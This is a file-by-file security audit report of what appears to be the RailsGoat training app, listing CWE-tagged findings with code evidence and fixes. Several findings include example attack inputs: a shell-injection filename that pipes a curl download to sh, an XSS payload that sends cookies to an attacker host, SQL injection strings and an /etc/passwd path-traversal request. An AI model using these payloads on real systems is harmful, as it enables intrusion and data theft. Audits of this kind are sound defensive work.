
## Dockerfile

### [LOW] Container runs as root
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
...
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so the application runs as root inside the container. If the Rails application is compromised (e.g., via RCE), the attacker has root privileges in the container, easing privilege escalation, container escape attempts, and tampering with the filesystem. Add a non-root user and `USER` directive.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: `params[:user]` is passed to `update` without strong parameters (`permit`). Any authenticated user who can reach this action can submit `user[admin]=true` (or any other attribute, e.g. `email`, `password`) and escalate any account — including their own — to administrator, or overwrite other users' credentials. Full account/privilege takeover.

### [HIGH] Authorization check bypassed when `admin_id` is "1"
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` (admin-only) before_action is skipped entirely whenever `admin_id == "1"`. Any authenticated non-admin can invoke admin actions (`update_user`, `delete_user`, `get_all_users`, `analytics`) simply by supplying `admin_id=1` in the request. Combined with the mass-assignment flaw, a normal user can delete arbitrary users or grant themselves admin. Broken access control on all admin functionality.

### [HIGH] Sensitive user data exposed without authorization (`get_user`)
- **File**: `app/controllers/admin_controller.rb:3,27-31`
- **CWE**: CWE-200 / CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: `get_user` is explicitly exempted from the admin authorization check, so any authenticated user can enumerate any user ID and view that user's data (including admin status rendered via `@admin_select`). IDOR/information disclosure of all user records.

### [MEDIUM] SQL injection via column/field names in analytics
- **File**: `app/controllers/admin_controller.rb:13,17`
- **CWE**: CWE-89
- **Evidence**:
```
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns raw attacker-controlled `params[:field]` keys, joined and passed to `Analytics.hits_by_ip`, which interpolates `fields` into the SELECT clause (typical implementation: `select fields`). An attacker can inject SQL via a crafted field key (e.g. `field[* FROM users;--]=1`), enabling data exfiltration from arbitrary tables. Requires admin access in normal flow, but reachable by non-admins due to the `admin_id=1` bypass above.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass on all mobile API endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-285 (Improper Authorization) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the global `authenticated` before_action, so every action in this API controller is reachable by unauthenticated users. Combined with the fact that `mobile_request?` only checks the `User-Agent` header (trivially spoofed, e.g. `curl -A "android"`), any anonymous attacker can access all actions in this controller. Impact depends on the data exposed below (full database dumps).

### [CRITICAL] Arbitrary class instantiation via user-controlled `constantize` leading to unauthenticated data exposure
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `params[:class]` is attacker-controlled and passed to `classify.constantize`, allowing an attacker to instantiate any constant in the application (e.g. `?class=user` → `User`, or any other class). Because authentication is skipped (see above), an unauthenticated attacker can call `?class=user` and dump **all** user records (`model.all.to_json`), including password hashes/tokens if serialized, or read any record by ID via `find`. Instantiating arbitrary non-ActiveRecord constants can also trigger unexpected initializer side effects. The class name should be restricted to an explicit allowlist of models.

_No other vulnerabilities found._

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification occurs on any state-changing request. An attacker can forge cross-site requests (e.g., fund transfers, profile changes, admin actions) on behalf of an authenticated victim whose session cookie is sent automatically.

### [HIGH] Authentication relies on static bearer token in cookie without rotation/verification
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-522 / CWE-798
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s) ||
```
- **Explanation**: Authentication is performed by looking up a user by a persistent `auth_token` stored in a cookie. If the token is long-lived, never rotated, and not signed/encrypted, any attacker who steals it (XSS, logs, network) gains permanent account access, and logout/session invalidation is impossible. Combined with disabled CSRF, a cookie-based auth token also enables CSRF login/session fixation.

### [MEDIUM] Open redirect via unvalidated redirect path
- **File**: `app/controllers/application_controller.rb:26`
- **CWE**: CWE-601
- **Evidence**:
```
path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
redirect_to path and reset_session if !current_user
```
- **Explanation**: `request.fullpath` is attacker-controlled (the request path/query string) and is embedded into the redirect URL without validation. A crafted URL such as `https://victim.com//evil.com/...` or a fullpath containing `//evil.com` can cause the redirect to an attacker-controlled site, enabling phishing after forced logout.

### [MEDIUM] No-op sanitizer allows CSS injection
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is exposed as a helper and returns its input unmodified. Any view using it to sanitize user-supplied CSS/font values is vulnerable to CSS injection, which can be used for content exfiltration (e.g., via `background:url()`) or UI redressing.

### [LOW] Bare rescue suppresses errors in access-control check
- **File**: `app/controllers/application_controller.rb:47`
- **CWE**: CWE-703
- **Evidence**:
```
rescue
   redirect = true
end
```
- **Explanation**: The bare `rescue` swallows all exceptions (including `NoMethodError`) during the authorization-related info check, potentially masking failures and letting inconsistent authorization states pass silently.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary class instantiation via unvalidated `constantize` on user input
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Unsafe Reflection)
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is fully attacker-controlled and passed to `constantize`, allowing instantiation of any class in the application (e.g., `Net::SMTP`, `File`, custom classes with dangerous constructors/initializers). Depending on available classes this can lead to SSRF, code execution, or DoS. It also feeds directly into the path traversal below.

### [CRITICAL] Arbitrary file read via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is used unsanitized as the file path passed to `send_file`. An attacker can request `?name=/etc/passwd&type=File` (or `../../config/database.yml`) to download any file readable by the application process, including source code, credentials, and secrets. There is no whitelist, base-path join, or authorization check tying the file to the current user.

### [MEDIUM] Uploaded files stored in web-accessible `public/` directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552 (Files or Directories Externally Accessible)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Uploaded benefit documents (potentially sensitive PII) are stored under `public/data`, so they are directly downloadable by anyone via `/data/<filename>` without authentication or access control, bypassing the controller entirely. Files should be stored outside `public/` and served through an authorized controller.

### [LOW] Reflected error message with unsanitized user input
- **File**: `app/controllers/benefit_forms_controller.rb:40`
- **CWE**: CWE-80 (XSS via reflected content)
- **Evidence**:
```ruby
flash.now[:error] = "Invalid file type. Accepted formats: PDF, DOC, DOCX, JPG, PNG. You uploaded: #{file_extension}"
```
- **Explanation**: `file_extension` derives from the attacker-controlled upload filename and is echoed into a flash message. Rails escapes it in ERB by default, so this is only exploitable if the view renders the flash with `raw`/`html_safe`; still, echoing raw attacker input into error messages is a weakness worth flagging.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled data with Marshal
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: `Marshal.load` on attacker-supplied input allows arbitrary object instantiation (e.g., `Gem::SpecFetcher`, `ERB` gadget chains), leading to remote code execution. An attacker simply POSTs a Base64-encoded malicious Marshal payload to `reset_password` and executes code on the server. Additionally, since the deserialized object is trusted and saved, an attacker can craft a `User` object for any id and overwrite any account's password without a valid token.

### [HIGH] Password reset performed without token verification (broken access control)
- **File**: `app/controllers/password_resets_controller.rb:5-12`
- **CWE**: CWE-620 / CWE-287
- **Evidence**:
```ruby
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
    user.save!
```
- **Explanation**: `reset_password` never validates a reset token; `confirm_token` is a separate action with no binding between the two. Anyone can directly call `reset_password` with a serialized user object (or once deserialization is fixed, a user id) and reset any account's password, enabling full account takeover.

### [HIGH] Predictable password reset tokens (MD5 of email + user id)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-341
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The token is just the user id plus an unsalted MD5 of the (often publicly known) email address. An attacker who knows a victim's email can compute the token themselves and reset the victim's password without ever receiving the email — full account takeover. Tokens should be cryptographically random (e.g., `SecureRandom.hex(32)`), stored hashed, and expire.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: `params[:email]` is interpolated and marked `html_safe`, bypassing Rails' output escaping. A victim clicking a crafted link like `/forgot_password?email=<script>document.location='https://evil/?c='+document.cookie</script>` gets attacker JavaScript executed in their session context.

### [LOW] User enumeration via differential responses
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  ...
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}"
```
- **Explanation**: The success/error messages reveal whether an email address is registered, allowing attackers to enumerate valid accounts.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control — IDOR in destroy
- **File**: `app/controllers/pay_controller.rb:28-35`
- **CWE**: CWE-639
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is fetched by ID without verifying it belongs to `current_user`. Any authenticated user can delete another user's direct-deposit record by supplying an arbitrary `id` (e.g., `DELETE /pay/123`). Fix: `current_user.pay.find_by_id(params[:id])`.

### [HIGH] Decryption oracle endpoint exposing sensitive data
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-200
- **Evidence**:
```
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: Any authenticated user can submit any ciphertext (e.g., another user's encrypted bank account number obtained from the `show` endpoint or database dump) and receive the plaintext back. There is no ownership check tying the ciphertext to `current_user`, turning the app into a general-purpose decryption oracle for bank account numbers.

### [MEDIUM] Sensitive bank data exposed via as_json without field filtering
- **File**: `app/controllers/pay_controller.rb:22-26`
- **CWE**: CWE-359
- **Evidence**:
```
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes all model attributes, including bank account/routing numbers (possibly encrypted, but combined with the decryption oracle above this yields full plaintext disclosure). The response should whitelist only non-sensitive fields.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open redirect via user-supplied `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12` (and `:7`)
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: After a successful login, the user is redirected to the raw `url` parameter with no validation that it is an internal path. An attacker can craft a phishing link such as `https://app.example.com/login?url=https://evil.example.com` (or `//evil.example.com`); the victim, believing the login flow is legitimate, is sent to the attacker-controlled site after authenticating. `redirect_to` accepts absolute URLs, so this is a classic open redirect usable for credential phishing and malware delivery. Fix by whitelisting local paths (e.g., `url.start_with?("/") && !url.start_with?("//")`) or using `only_path: true` when parsing.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic backtracking regex on user input
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333 (also CWE-400)
- **Evidence**:
```ruby
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The endpoint is unauthenticated (see `skip_before_action :authenticated`) and applies a regex with nested/overlapping quantifiers to attacker-controlled `params[:email]`. Crafted input such as a long run of `a.` characters without a matching suffix triggers catastrophic backtracking, pinning a worker thread per request. Even with Rails 8's default `Regexp.timeout = 1`, an attacker can issue many concurrent requests to exhaust server resources (CPU/thread pool), causing denial of service for all users.

### [HIGH] ReDoS via nested quantifier `(a+)+` on user input
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333 (also CWE-400)
- **Evidence**:
```ruby
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The canonical exponential-backtracking pattern `(a+)+` is applied to unauthenticated, attacker-controlled `params[:username]`. Input like `"a" * 30 + "b"` causes exponential matching time; the 1-second `Regexp.timeout` caps each request but repeated concurrent requests still consume a full second of CPU and a worker thread each, enabling trivial resource-exhaustion DoS.

### [MEDIUM] Authentication bypass on controller actions
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-288 / CWE-862
- **Evidence**:
```ruby
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: All actions in this controller, including the ReDoS-vulnerable validation endpoints, are reachable without any authentication. This removes the access-control barrier that would otherwise limit exploitation of the ReDoS endpoints to trusted users, allowing any anonymous internet user to launch the resource-exhaustion attacks described above.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: `params[:user][:id]` is interpolated directly into the SQL string. An attacker submits e.g. `id: "' OR 1=1 --"` (or blind/UNION payloads via the JSON endpoint) to retrieve or target arbitrary user records, bypassing any scoping. Impact: full database read/manipulation depending on the query context.

### [HIGH] Broken access control — any user can update any account
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the target user is `current_user`. An authenticated attacker supplies another user's `id` and modifies that account's email, name, or password (lines 33-35), leading to full account takeover of arbitrary users.

### [HIGH] Mass assignment via `permit!`
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every parameter, so on `create` an attacker can set protected attributes such as `admin: true` (or any other sensitive column) in the signup request, escalating privileges at registration.

### [MEDIUM] Privilege escalation via `admin` attribute in update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-269
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The update whitelist includes the `admin` flag, so any authenticated user can send `user[admin]=true` to promote themselves to administrator.

## app/controllers/work_info_controller.rb

### [HIGH] Broken access control (IDOR) — arbitrary user profile access
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller loads any user by an attacker-supplied `user_id` and only blocks non-existent users and admins. There is no check that the requested user is the authenticated user (`current_user`). Any logged-in user can enumerate `user_id` values and view other users' work information (work info is typically sensitive PII), a classic Insecure Direct Object Reference.

## app/models/benefits.rb

### [HIGH] Path traversal via unsanitized uploaded filename
- **File**: `app/models/benefits.rb:6-7`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is attacker-controlled (multipart upload filename). A filename like `../../config/initializers/evil.rb` escapes `public/data` and lets the attacker overwrite arbitrary files writable by the app user (e.g., app code, cron files), leading to remote code execution or defacement.

### [CRITICAL] OS command injection in backup via `system`
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is interpolated unescaped into a shell command. A filename such as `x; curl attacker.sh | sh; #` results in `cp ... x; curl ... | sh; #`, executing arbitrary commands as the application user. Full server compromise. Fix: use `FileUtils.cp` with sanitized/basename'd filenames, never shell interpolation.

## app/models/user.rb

### [CRITICAL] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-328
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
...
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: MD5 is fast and unsalted, so password hashes can be cracked rapidly with rainbow tables/GPU brute force. A database leak exposes all user credentials. Use bcrypt/argon2 with per-user salts.

### [MEDIUM] User enumeration via authentication error messages
- **File**: `app/models/user.rb:44,48`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
...
raise "Incorrect Password!"
```
- **Explanation**: Distinct errors for "email doesn't exist" vs "incorrect password" let attackers enumerate valid registered email addresses.

### [MEDIUM] Auth token derived deterministically from user ID
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```
self[column] = Encryption.encrypt_sensitive_value(self.id)
```
- **Explanation**: The auth token is an encryption of the sequential user ID rather than a random value. If the encryption is deterministic or the key is weak/known, tokens are predictable, allowing session hijacking of any user by ID. Use `SecureRandom` tokens.

## app/models/work_info.rb

### [HIGH] Hardcoded encryption key (constant `KEY`)
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-798
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The AES key is sourced from a global constant `KEY` rather than per-user or environment-managed secret material. In this codebase (RailsGoat) `KEY` is a hardcoded value committed to source control. Anyone with source access (or a leaked repo) can decrypt every user's SSN. Keys must be stored in a secrets manager/environment config, not in code.

### [HIGH] Plaintext SSN stored in database (encryption callback disabled)
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook is commented out, so `self.SSN` is persisted in cleartext while `encrypted_ssn` is never populated. Any database read access (SQL injection elsewhere, DB dump, backups, logs) exposes all users' SSNs directly. `decrypt_ssn`/`last_four` would also fail on records without `encrypted_ssn`.

### [MEDIUM] Unauthenticated AES-CBC encryption (malleable ciphertext / padding oracle)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.decrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: AES-CBC is used without any message authentication code (HMAC) or AEAD mode. Ciphertext is malleable: an attacker with write access to `encrypted_ssn` (e.g., via a parameter-modification flaw) can flip ciphertext bits to alter decrypted SSN digits, and CBC padding errors during `aes.final` can leak decryption oracles in a request/response context. Use AES-GCM or encrypt-then-MAC.

### [LOW] Hardcoded 256-bit key slice from possibly shorter secret
- **File**: `app/models/work_info.rb:15`
- **CWE**: CWE-326
- **Evidence**:
```
aes.key = key[0..31]
```
- **Explanation**: The key is truncated to the first 32 bytes of `KEY`. If `KEY` is shorter than 32 bytes, `key[0..31]` silently returns fewer bytes and `aes.key=` raises, or if `KEY` is a low-entropy string the effective key strength is reduced. Derive the key properly (e.g., PBKDF2/HKDF from a strong secret).

## app/views/layouts/shared/_header.html.erb

### [HIGH] Reflected/Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied (set at signup/profile update). Calling `.html_safe` bypasses Rails' automatic ERB escaping, so a first name containing e.g. `<img src=x onerror=alert(document.cookie)>` is rendered as raw HTML in the header on every page for every viewer. This enables stored XSS — session/cookie theft, CSRF token exfiltration, or keylogging against any user (including admins) who views a page while the attacker's name is displayed. Fix: remove `.html_safe` and let ERB escape the value.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
// VULNERABLE: Directly writing user input to DOM
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The fragment (`#...`) is never sent to the server, so no server-side encoding or CSP nonce protection applies here. An attacker crafts a URL like `https://host/sessions/new#lang=<img src=x onerror=alert(document.cookie)>` and sends it to a victim. The script decodes the fragment value and injects it directly into the DOM via `document.write`, executing arbitrary JavaScript in the context of the login page — enabling credential harvesting (this is a login form), session token theft, or phishing overlay.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb:2-4`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The token salt and encryption IV are hardcoded in the repository. Anyone with access to the source (repo leak, insider, public repo) can forge access tokens whose hashing uses `ACCESS_TOKEN_SALT`, and decrypt/encrypt data using the fixed IV. A static IV additionally weakens CBC-mode encryption (identical plaintext blocks produce identical ciphertext, enabling pattern analysis and chosen-plaintext attacks). Both values should be moved to environment variables/secret manager and rotated, and the IV should be randomly generated per encryption operation.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded directly in the source for all non-production environments. Anyone with access to the repository (or the deployed source code) learns the key, and the same value is reused across all non-production deployments. If this key is used for encryption, signing, or token generation, an attacker who obtains it can forge or decrypt protected data. Additionally, because the production branch is empty, a misconfiguration (e.g., `RAILS_ENV` not set to `production` in a deployed environment) would silently fall back to this publicly known key. The key should be loaded from environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [HIGH] Session cookie exposed to JavaScript (`httponly: false`)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly marked `httponly: false`, making it readable via `document.cookie` from JavaScript. Any XSS vulnerability in the application (or a compromised third-party script) allows an attacker to steal the session cookie and hijack the victim's authenticated session. The session store is a cookie store, so the cookie contains the signed session data itself. Fix by removing `httponly: false` (HttpOnly is the default) and adding `secure: true` in production.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated EOL base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 reached end-of-life (Ruby 2.6 EOL March 2022) and is affected by multiple known CVEs (e.g., CVE-2021-41817 date-parsing DoS, CVE-2021-33621 HTTP response splitting in WEBrick, CVE-2022-25858 REXML DoS). Running an EOL interpreter means no security patches are ever applied to the image, leaving the application exposed to publicly documented, exploitable vulnerabilities. The image should be rebuilt on a supported Ruby version.
